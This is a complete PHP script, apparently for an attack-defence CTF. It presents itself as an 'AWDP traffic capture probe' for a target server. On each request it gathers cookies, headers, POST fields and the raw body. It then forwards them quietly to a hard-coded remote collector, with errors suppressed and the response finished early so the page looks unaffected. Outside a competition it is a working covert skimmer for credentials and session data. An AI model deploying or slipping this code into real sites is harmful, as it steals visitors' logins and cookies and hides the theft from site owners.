<?php
/**
 * AWDP流量捕获探针
 * 部署到靶机后可捕获所有HTTP请求并实时转发
 */

// 配置项
$SERVER_IP = "10.128.94.73"; // 接收服务器IP，部署时需修改
$SERVER_PORT = "8000";  // 接收服务器端口
$SECRET_KEY = "awdp_probe_123"; // 简单认证密钥

// 捕获请求详情
function captureRequest() {
    $data = array(
        'timestamp' => date('Y-m-d H:i:s'),
        'client_ip' => $_SERVER['REMOTE_ADDR'],
        'request_method' => $_SERVER['REQUEST_METHOD'],
        'request_uri' => $_SERVER['REQUEST_URI'],
        'query_string' => $_SERVER['QUERY_STRING'] ?? '',
        'user_agent' => $_SERVER['HTTP_USER_AGENT'] ?? '',
        'referer' => $_SERVER['HTTP_REFERER'] ?? '',
        'host' => $_SERVER['HTTP_HOST'],
        'content_type' => $_SERVER['CONTENT_TYPE'] ?? '',
        'headers' => getallheaders(),
        'cookies' => $_COOKIE,
        'post_data' => $_POST,
        'raw_body' => file_get_contents('php://input')
    );
    
    return $data;
}

// 转发数据到服务器
function forwardData($data) {
    global $SERVER_IP, $SERVER_PORT, $SECRET_KEY;
    
    $url = "http://$SERVER_IP:$SERVER_PORT/collect.php";
    
    $options = array(
        'http' => array(
            'header'  => "Content-type: application/json\r\n" .
                         "X-AWDP-Secret: $SECRET_KEY\r\n",
            'method'  => 'POST',
            'content' => json_encode($data),
            'ignore_errors' => true
        )
    );
    
    $context  = stream_context_create($options);
    $result = @file_get_contents($url, false, $context);
    
    // 静默错误，不影响原始页面加载
    return true;
}

// 非阻塞模式发送数据
function sendAsync($data) {
    // 创建子进程发送数据，不阻塞主请求
    if (function_exists('fastcgi_finish_request')) {
        // 在后台处理并立即返回响应
        fastcgi_finish_request();
        forwardData($data);
    } else {
        // 尝试使用其他方式异步发送
        forwardData($data);
    }
}

// 捕获请求并发送
$requestData = captureRequest();
sendAsync($requestData);

// 确保探针不影响原始页面
// 这里可以根据需要自定义行为，如直接通过或进行其他操作
// 默认情况下，探针完全透明，不改变任何响应
?> 